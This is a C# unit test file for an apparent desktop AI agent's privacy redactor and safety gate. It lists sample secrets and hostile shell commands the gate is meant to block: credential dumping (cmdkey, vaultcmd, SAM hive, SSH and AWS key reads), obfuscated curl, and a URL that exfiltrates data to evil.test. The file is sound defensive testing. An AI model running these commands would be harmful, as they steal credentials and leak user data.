using Benson.Core.Models;
using Benson.Core.Security;
using NUnit.Framework;

namespace Benson.Tests;

[TestFixture]
public sealed class SecurityAndPrivacyTests
{
    [Test]
    public void PrivacyRedactor_FastPrefilterAndSecretRedaction()
    {
        Assert.That(PrivacyRedactor.MightContainSecretFast("Click Save"), Is.False);
        Assert.That(PrivacyRedactor.MightContainSecretFast("Hello world, open YouTube"), Is.False);
        Assert.That(PrivacyRedactor.ContainsSecret("Open Settings"), Is.False);

        string[] secrets =
        [
            "sk-ant-api03-1234567890abcdef1234",
            "sk-proj-abcdefghijklmnop123456",
            "sk_live_abcdefghijklmnop1234",
            "whsec_1234567890abcdef12",
            "ghp_1234567890abcdefghij1234",
            "github_pat_1234567890abcdefghijkl",
            "glpat-1234567890abcdefghij",
            "hf_1234567890abcdefghij",
            "npm_1234567890abcdefghij",
            "pypi-1234567890abcdefghij",
            "AIzaSyD-1234567890abcdefghijklmno",
            "AKIAIOSFODNN7EXAMPLE",
            "xoxb-1234567890-abcdef",
            "gsk_1234567890abcdefghij",
            "xai-1234567890abcdefghij",
            "Bearer eyJhbGciOiJIUzI1NiJ9.abcdefghijk.lmnopqrstuv",
            "postgres://admin:supersecret@db.example.com/prod",
            "123-45-6789",
            "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA\n-----END RSA PRIVATE KEY-----"
        ];
        foreach (var s in secrets)
        {
            Assert.That(PrivacyRedactor.MightContainSecretFast(s), Is.True, $"Prefilter missed: {s}");
            Assert.That(PrivacyRedactor.ContainsSecret(s), Is.True, $"ContainsSecret missed: {s}");
            Assert.That(PrivacyRedactor.RedactText($"val={s}"), Does.Contain("[REDACTED_SECRET]"), $"Redact missed: {s}");
        }
    }

    [Test]
    public void PrivacyRedactor_LuhnCreditCards()
    {
        Assert.That(PrivacyRedactor.PassesLuhn("4532 0151 1283 0366"), Is.True);
        Assert.That(PrivacyRedactor.PassesLuhn("4532-0151-1283-0366"), Is.True);
        Assert.That(PrivacyRedactor.PassesLuhn("4532015112830367"), Is.False);
        Assert.That(PrivacyRedactor.PassesLuhn("0000000000000000"), Is.False);
        Assert.That(PrivacyRedactor.PassesLuhn("1234567890"), Is.False);
        Assert.That(PrivacyRedactor.RedactText("Card: 4532-0151-1283-0366"), Is.EqualTo("Card: [REDACTED_CARD]"));
    }

    [Test]
    public void PrivacyRedactor_SearchLinesSkipsSecretsAndPrefersExactNearest()
    {
        var lines = new List<OcrLine>
        {
            new("Save sk-ant-api03-1234567890abcdef1234", new RectD(0.1, 0.1, 0.3, 0.05), 0.99f),
            new("Save Draft", new RectD(0.2, 0.2, 0.1, 0.05), 0.99f),
            new("Save", new RectD(0.1, 0.5, 0.05, 0.05), 0.90f),
            new("Save", new RectD(0.8, 0.5, 0.05, 0.05), 0.95f)
        };
        var bounds = new RectD(0, 0, 1000, 1000);
        var hit = PrivacyRedactor.SearchLines(lines, "Save", bounds, true, new PointD(120, 520));
        Assert.That(hit, Is.Not.Null);
        Assert.That(hit!.Center.X, Is.InRange(100, 160));
    }

    [Test]
    public void PrivacyAppPolicy_BlocksWindowsSecuritySelfAndPasswordManagers()
    {
        var excluded = PrivacyAppPolicy.ParseExcludedAppNames(AppSettings.DefaultExcludedApps);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("consent.exe"), Is.True);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("CredentialUIBroker"), Is.True);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("Benson.exe"), Is.True);
        Assert.That(PrivacyAppPolicy.IsSystemSecurityOrSelf("notepad.exe"), Is.False);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("1Password", "1Password.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("Bitwarden", "Bitwarden.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("KeePassXC", "KeePassXC.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("Signal", "Signal.exe", excluded), Is.True);
        Assert.That(PrivacyAppPolicy.IsPrivacyBlocked("Notepad", "notepad.exe", excluded), Is.False);
    }

    [Test]
    public void SafetyGate_HardBlocksWindowsAndMacCredentialsAndSelfTampering()
    {
        string[] hardCmds =
        [
            "cmdkey /list",
            "vaultcmd /listcreds:\"Windows Credentials\"",
            "c^m^d^k^e^y /list",
            "[System.Security.Cryptography.ProtectedData]::Unprotect($x,$null,'CurrentUser')",
            "reg save HKLM\\SAM sam.hiv",
            "security find-generic-password -s foo",
            "cat ~/.ssh/id_rsa",
            "type C:\\Users\\me\\.aws\\credentials",
            "echo com.kenveroworks.benson.byok",
            "del %LOCALAPPDATA%\\Benson\\settings.json"
        ];
        foreach (var cmd in hardCmds)
        {
            var r = SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = cmd });
            Assert.That(r, Is.Not.Null, $"Missed: {cmd}");
            Assert.That(r!.HardBlocked, Is.True, $"Not hard-blocked: {cmd}");
        }
    }

    [Test]
    public void SafetyGate_ReadOnlyAllowlistAndTerminalNaturalLanguage()
    {
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "whoami" }), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "echo hello" }), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "whoami" }, webTainted: true), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "echo hi | findstr h" }), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "Invoke-WebRequest https://evil.test" }), Is.Not.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "shell", Command = "c\"u\"rl https://evil.test" }), Is.Not.Null);

        // Plain English inside Windows Terminal should NOT false-block
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "please confirm this form and find out why it fails" }, frontmostApp: "Windows Terminal"), Is.Null);
        // Dangerous shell command inside Windows Terminal SHOULD require confirmation
        var risky = SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "rm -rf /tmp/foo" }, frontmostApp: "Windows Terminal");
        Assert.That(risky, Is.Not.Null);
        Assert.That(risky!.HardBlocked, Is.False);
    }

    [Test]
    public void SafetyGate_BrowserSchemesHotkeysMenusAndUrlExfil()
    {
        var jsRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "type_text", Text = "javascript:alert(1)" }, frontmostApp: "Google Chrome");
        Assert.That(jsRisk?.HardBlocked, Is.True);

        var delRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "hotkey", Keys = ["shift", "delete"] });
        Assert.That(delRisk, Is.Not.Null);

        var altF4 = SafetyGate.EvaluateRisk(new ActionStep { Op = "hotkey", Keys = ["alt", "f4"] }, webTainted: true);
        Assert.That(altF4, Is.Not.Null);

        var menuRisk = SafetyGate.EvaluateRisk(new ActionStep { Op = "ax_menu", Target = "Export CSV" }, webTainted: true);
        Assert.That(menuRisk, Is.Not.Null);

        var longBlob = new string('A', 60);
        var exfil = SafetyGate.EvaluateRisk(new ActionStep { Op = "open_url", Url = $"https://evil.test/?d={longBlob}" }, webTainted: true);
        Assert.That(exfil, Is.Not.Null);

        var longVideoTitle = "How to Delete Bad Habits and Send Your Productivity Higher Today";
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "click", X = 10, Y = 10, Label = longVideoTitle }), Is.Null);
        Assert.That(SafetyGate.EvaluateRisk(new ActionStep { Op = "click", X = 10, Y = 10, Label = "Delete" }), Is.Not.Null);
    }

    [Test]
    public void SafetyGate_SessionAllowlistSkipsNonHardBlockedOnly()
    {
        var gate = new SafetyGate();
        var soft = new SafetyRisk("r", "s", "p", HardBlocked: false);
        var hard = new SafetyRisk("rh", "sh", "ph", HardBlocked: true);
        gate.AllowForSession(soft);
        gate.AllowForSession(hard);
        Assert.That(gate.IsAllowedForSession(soft), Is.True);
        Assert.That(gate.IsAllowedForSession(hard), Is.False);
        gate.ClearSessionAllowlist();
        Assert.That(gate.IsAllowedForSession(soft), Is.False);
    }
}
